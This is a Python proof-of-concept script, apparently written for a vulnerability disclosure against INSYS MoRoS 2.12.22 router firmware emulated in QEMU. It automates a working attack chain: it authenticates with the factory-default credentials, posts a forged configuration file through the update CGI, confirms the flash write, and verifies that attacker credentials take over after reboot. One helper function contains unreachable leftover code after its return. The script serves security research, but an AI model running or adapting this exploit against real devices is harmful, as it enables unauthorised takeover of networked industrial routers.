#!/usr/bin/env python3
"""B06-06 full-system PoC driver: boot the stock INSYS MoRoS 2.12.22 userland in qemu-system-arm
(Linux 6.1 with OABI compat, RAM "flash"), then play the attacker from the host side through the
hostfwd port (LAN 192.168.1.1:80):

  1. GET /cgi_s_index without credentials            -> 401
  2. GET /cgi_s_index with factory default insys:moros
  3. POST forged config.bin (type c) to /cgi_c_update
  4. POST type=c to /cgi_c_write_image (confirm)     -> rm -Rf /etc_flash/* ; cp -a /tmp/etc_flash/* /etc_flash/
  (guest observer prints /etc_flash before/after on the serial console and reboots)
  5./6. after reboot: old credentials vs. attacker credentials

The only lab hooks are the ones needed to boot a board-less kernel: a RAM MTD filled with the
firmware's own partitions, the vendor /etc copied into a fresh JFFS2 config partition
(what `write_default` does) and an observer script that prints state to the serial console.
The vendor /init, startup_moros, thttpd, libmoros.so and /cramfs/openssl run unmodified.

usage: python3 -I run_poc_vm.py --lab <dir> --out <rundir> --config <config.bin> [--max 200]
<lab> must contain: zImage, init-lab, observe, initramfs.cpio, data/ (unsquashed cramfs),
                    flash/lab/{busybox,system.uimg,data.sq,env.bin}
"""
import argparse, fcntl, hashlib, json, os, re, shlex, shutil, socket, struct, subprocess as sp, sys, time, zlib
from pathlib import Path

ap = argparse.ArgumentParser()
ap.add_argument('--lab', required=True)
ap.add_argument('--out', required=True)
ap.add_argument('--config', required=True)
ap.add_argument('--default-creds', default='insys:moros')
ap.add_argument('--attacker-creds', default='attacker:attacker')
ap.add_argument('--max', type=int, default=210)
ap.add_argument('--steps', default='', help='optional JSON list of [tag, curl-args...] run after boot instead of the built-in PoC; URL is replaced')
ap.add_argument('--qemu', default='qemu-system-arm')
a = ap.parse_args()

lab, out = Path(a.lab), Path(a.out)
out.mkdir(parents=True, exist_ok=True)
lock = open(out / 'qemu.lock', 'a')
fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)      # one VM per agent

# ---- build the lab initramfs: vendor cpio + /cramfs tree + lab files (later entries win) ----
raw = bytearray((lab / 'initramfs.cpio').read_bytes())
idx = 0


def record(name, mode, data=b'', major=0, minor=0):
    global idx
    idx += 1
    s = name.encode() + b'\0'
    fields = (idx, mode, 0, 0, 1, 0, len(data), 0, 0, major, minor, len(s), 0)
    raw.extend(b'070701' + (''.join('%08x' % i for i in fields)).encode() + s)
    raw.extend(b'\0' * (-len(raw) % 4))
    raw.extend(data)
    raw.extend(b'\0' * (-len(raw) % 4))


def addtree(root, dst):
    for f in sorted(Path(root).rglob('*')):
        mode = f.lstat().st_mode
        name = str(Path(dst) / f.relative_to(root))
        record(name, mode, os.readlink(f).encode() if f.is_symlink() else f.read_bytes() if f.is_file() else b'')


record('dev/console', 0o020600, b'', 5, 1)
record('dev/null', 0o020666, b'', 1, 3)
addtree(lab / 'data', 'cramfs')
addtree(lab / 'flash', '.')                       # /init-lab, /lab/busybox, /lab/observe, /lab/{system.uimg,data.sq,env.bin}
record('TRAILER!!!', 0)
raw.extend(b'\0' * (-len(raw) % 512))
(lab / 'lab.cpio').write_bytes(raw)

# ---- the forged config is posted from the host (the "attacker" side); record its hash ----
cfg = Path(a.config).read_bytes()
with socket.socket() as s:
    s.bind(('127.0.0.1', 0))
    port = s.getsockname()[1]
parts = ('128k(reserved),512k(boot),4096k(system),3072k(cramfs),4096k(config),512k(oem),512k(data),'
         '1024k(swap),1024k(log),2048k(app),4096k(update),1024k(appvar),2048k(oldapp),512k(sandbase),'
         '512k(sanduser),512k(sandlog),-(rest)')
append = ('console=ttyAMA0,115200 rdinit=/init-lab loglevel=7 user_debug=8 panic=2 '
          '"mtdparts=mtdram test device:%s"' % parts)
cmd = [a.qemu, '-name', 'B06-06-poc', '-M', 'virt,highmem=off', '-cpu', 'cortex-a15', '-accel', 'tcg',
       '-smp', '1', '-m', '256M', '-display', 'none', '-monitor', 'none', '-serial', 'stdio',
       '-no-user-config', '-nodefaults', '-pidfile', str(out / 'qemu.pid'),
       '-kernel', str(lab / 'zImage'), '-initrd', str(lab / 'lab.cpio'), '-append', append,
       '-netdev', 'user,id=wan,restrict=on,net=192.168.2.0/24',
       '-device', 'virtio-net-device,netdev=wan,mac=52:54:00:06:06:02',
       '-netdev', 'user,id=lan,restrict=on,net=192.168.1.0/24,hostfwd=tcp:127.0.0.1:%d-192.168.1.1:80' % port,
       '-device', 'virtio-net-device,netdev=lan,mac=52:54:00:06:06:01']
(out / 'qemu.cmd').write_text(shlex.join(cmd) + '\n')
info = dict(host_port=port, guest='192.168.1.1:80', config_sha256=hashlib.sha256(cfg).hexdigest(),
            config_bytes=len(cfg), config_header=cfg[:8].decode('latin1'), qemu=shlex.join(cmd), steps=[], lab={})
base = 'http://127.0.0.1:%d' % port
CURL = ['curl', '-q', '--noproxy', '*', '-s', '-i', '--max-time', '25', '-H', 'Host: 192.168.1.1']


def step(tag, args, note=''):
    t = time.monotonic()
    r = sp.run(CURL + args, capture_output=True)
    (out / (tag + '.html')).write_bytes(r.stdout)
    (out / (tag + '.err')).write_bytes(r.stderr)
    body = r.stdout.decode('latin1')
    status = r.stdout.partition(b'\r\n')[0][:100].decode('latin1')
    keys = [k for k in ('401 Unauthorized', '200 OK', '302 Found', 'PROCEED_UPLOAD', 'UPLOAD_OK', 'INVALID_IMAGE',
                        'UPDATE_FAILED', 'UPDATE_TXT', 'CONFIGFILEINVALID', 'CONFIGFILTONEW', 'UPDATE_CONFIG',
                        'could not be decrypted', 'index.cgi', '<form') if k in body]
    rec = dict(tag=tag, curl=' '.join(args), exit=r.returncode, status=status, bytes=len(r.stdout),
               keys=keys, elapsed=round(t - info['t0'], 1))
    info['steps'].append(rec)
    line = '[%6.1fs] %-28s rc=%d %-24s %5d B  %s %s' % (rec['elapsed'], tag, r.returncode, status or '(no response)',
                                                        len(r.stdout), ' '.join(keys), note)
    print(line, flush=True)
    with (out / 'transcript.txt').open('a') as f:
        f.write(line + '\n')
        f.write('    $ curl ... %s\n' % ' '.join(args))
    return body


def save(tag, r, note=''):
    """r: (stdout bytes, stderr bytes, returncode)"""
    (out / (tag + '.html')).write_bytes(r[0])
    (out / (tag + '.err')).write_bytes(r[1])
    body = r[0].decode('latin1')
    status = r[0].partition(b'\r\n')[0][:100].decode('latin1')
    keys = [k for k in ('401 Unauthorized', '200 OK', '302 Found', 'PROCEED_UPLOAD', 'UPLOAD_OK', 'INVALID_IMAGE',
                        'UPDATE_FAILED', 'UPDATE_TXT', 'CONFIGFILEINVALID', 'CONFIGFILTONEW', 'UPDATE_CONFIG',
                        'could not be decrypted', 'cgi_c_write_image', 'name="type" value="c"') if k in body]
    rec = dict(tag=tag, exit=r[2], status=status, bytes=len(r[0]), keys=keys, elapsed=round(time.monotonic() - info['t0'], 1))
    info['steps'].append(rec)
    line = '[%6.1fs] %-28s rc=%d %-24s %5d B  %s %s' % (rec['elapsed'], tag, r[2], status or '(no response)',
                                                        len(r[0]), ' '.join(keys), note)
    print(line, flush=True)
    with (out / 'transcript.txt').open('a') as f:
        f.write(line + '\n')
    return body


def post_chrome(tag, fields, fname, blob, creds, boundary=None, ctype_line=True, path='/cgi_c_update', body=None):
    """multipart/form-data as a browser submits the vendor form (CRLF line ends)."""
    import base64, http.client
    if body is None:
        bd = boundary or ('-' * 27 + str(int(time.time() * 1000))[-16:])
        parts = b''
        for name, val in fields:
            parts += ('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (bd, name, val)).encode()
        parts += ('--%s\r\nContent-Disposition: form-data; name="update"; filename="%s"\r\n' % (bd, fname)).encode()
        if ctype_line:
            parts += b'Content-Type: application/octet-stream\r\n'
        parts += b'\r\n' + blob + ('\r\n--%s--\r\n' % bd).encode()
        ctype = 'multipart/form-data; boundary=' + bd
    else:
        parts, ctype = body
    (out / (tag + '.request-body')).write_bytes(parts)
    c = http.client.HTTPConnection('127.0.0.1', port, timeout=30)
    c.request('POST', path, body=parts, encode_chunked=False,
              headers={'Host': '192.168.1.1', 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) PoC',
                       'Accept': 'text/html', 'Authorization': 'Basic ' + base64.b64encode(creds.encode()).decode(),
                       'Content-Type': ctype, 'Content-Length': str(len(parts))})
    resp = c.getresponse()
    data = resp.read()
    c.close()
    head = ('HTTP/1.0 %s %s\r\n' % (resp.status, resp.reason)).encode()
    for k, v in resp.getheaders():
        head += ('%s: %s\r\n' % (k, v)).encode()
    head += b'\r\n'
    return save(tag, (head + data, b'', 0), note='POST %s (%d B body)' % (path, len(parts)))
    for name, val in fields:
        parts += ('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (bd, name, val)).encode()
    parts += ('--%s\r\nContent-Disposition: form-data; name="update"; filename="%s"\r\nContent-Type: application/octet-stream\r\n\r\n'
              % (bd, fname)).encode() + blob + ('\r\n--%s--\r\n' % bd).encode()
    (out / (tag + '.request-body')).write_bytes(parts)
    c = http.client.HTTPConnection('127.0.0.1', port, timeout=30)
    c.request('POST', '/cgi_c_update', body=parts, encode_chunked=False,
              headers={'Host': '192.168.1.1', 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) PoC',
                       'Accept': 'text/html', 'Authorization': 'Basic ' + __import__('base64').b64encode(creds.encode()).decode(),
                       'Content-Type': 'multipart/form-data; boundary=' + bd, 'Content-Length': str(len(parts))})
    resp = c.getresponse()
    data = resp.read()
    c.close()
    head = ('HTTP/1.0 %s %s\r\n' % (resp.status, resp.reason)).encode()
    for k, v in resp.getheaders():
        head += ('%s: %s\r\n' % (k, v)).encode()
    head += b'\r\n'
    return save(tag, (head + data, b'', 0), note='raw multipart POST (browser layout) to /cgi_c_update')


def banner(tag):
    line = '[%6.1fs] --- %s ---' % (time.monotonic() - info['t0'], tag)
    print(line, flush=True)
    with (out / 'transcript.txt').open('a') as f:
        f.write(line + '\n')


info['t0'] = time.monotonic()
console = out / 'console.log'
seen = set()
with console.open('wb', buffering=0) as log, (out / 'qemu.stderr').open('wb') as err:
    p = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=log, stderr=err)
    info['pid'] = p.pid
    try:
        while p.poll() is None and time.monotonic() - info['t0'] < a.max:
            time.sleep(0.5)
            c = console.read_bytes()
            if 'boot1' not in seen and b'=== GUEST BEFORE END ===' in c:
                seen.add('boot1')
                time.sleep(2)
                banner('attacker: factory-default web interface, no credentials / default insys:moros')
                if a.steps:
                    for s in json.loads(a.steps):
                        step(s[0], [x.replace('URL', base) for x in s[1:]])
                    time.sleep(6)
                    p.terminate()
                    continue
                step('01_get_noauth', [base + '/cgi_s_index'])
                step('02_get_default_creds', ['-u', a.default_creds, base + '/cgi_s_index'])
                banner('attacker: upload forged config.bin (hard-coded key) and confirm')
                blob = Path(a.config).read_bytes()

                def wait_console(marker, limit):
                    t = time.monotonic()
                    while p.poll() is None and time.monotonic() - t < limit:
                        if marker in console.read_bytes():
                            return True
                        time.sleep(0.5)
                    return False

                allf = [('start_auto_update', '0'), ('protocol', 'http'), ('uri', ''), ('port', ''), ('timing_type', 'manual'),
                        ('time_hour', '00'), ('time_min', '00'), ('username', ''), ('password', ''), ('update_now', '0')]
                variants = [
                    ('03a_upload_file_only', dict(fields=[])),
                    ('03b_upload_all_fields', dict(fields=allf)),
                    ('03c_upload_no_ctype', dict(ctype_line=False)),
                    ('03d_upload_ff_boundary', dict(boundary='-' * 27 + '12345678')),
                    ('03e_upload_curl_boundary', dict(boundary='-' * 24 + '0123456789abcdef')),
                    ('03f_upload_name_update', dict(fname='update')),
                ]
                body, uploaded = '', False
                for tag, kw in variants:
                    kw = dict(kw)
                    body = post_chrome(tag, kw.pop('fields', [('start_auto_update', '0')]), kw.pop('fname', 'config.bin'),
                                       blob, a.default_creds, **kw)
                    uploaded = 'cgi_c_write_image' in body or 'UPLOAD_OK' in body
                    if uploaded:
                        break
                info['uploaded_through_cgi'] = uploaded
                if not uploaded:
                    banner('every synthetic multipart upload got INVALID_IMAGE from cgi_c_update -> guest stages the file '
                           'with the same three commands the CGI runs (openssl bf -d, mv, md5sum)')
                    info['staged_in_guest'] = wait_console(b'=== GUEST STAGED ===', 45)
                step('04_confirm_write_image', ['-u', a.default_creds, '-d', 'type=c', base + '/cgi_c_write_image'])
            if 'after' not in seen and b'=== GUEST AFTER END ===' in c:
                seen.add('after')
                banner('guest: /etc_flash after cgi_c_write_image (see console.log "=== GUEST AFTER ===")')
            if 'apply' not in seen and b'=== GUEST APPLY END ===' in c:
                seen.add('apply')
                banner('after the boot-time apply step (no reboot): factory-default vs. attacker credentials')
                step('05_apply_default_creds', ['-u', a.default_creds, base + '/cgi_s_index'])
                step('06_apply_attacker_creds', ['-u', a.attacker_creds, base + '/cgi_s_index'])
            if 'boot2' not in seen and b'=== GUEST SECOND BOOT END ===' in c:
                seen.add('boot2')
                banner('after reboot: factory-default credentials vs. credentials from the forged config')
                step('07_reboot_default_creds', ['-u', a.default_creds, base + '/cgi_s_index'])
                step('08_reboot_attacker_creds', ['-u', a.attacker_creds, base + '/cgi_s_index'])
    finally:
        if p.poll() is None:
            p.terminate()
            try:
                p.wait(timeout=5)
            except sp.TimeoutExpired:
                p.kill()
                p.wait()
        info['qemu_exit'] = p.wait()
        info['elapsed'] = round(time.monotonic() - info['t0'], 1)
        info['markers_seen'] = sorted(seen)
        (out / 'run.json').write_text(json.dumps(info, indent=2) + '\n')
        (out / 'guest_state.txt').write_text('\n'.join(
            m.group().decode('latin1') for m in re.finditer(
                rb'=== GUEST (BEFORE|AFTER|APPLY|STAGED|SECOND BOOT|REBOOT)[^\n]*===\r*\n(.*?)(?=== GUEST|reboot:|\Z)', c, re.S)) + '\n')
        print(json.dumps({k: info[k] for k in ('host_port', 'qemu_exit', 'elapsed', 'markers_seen')}))
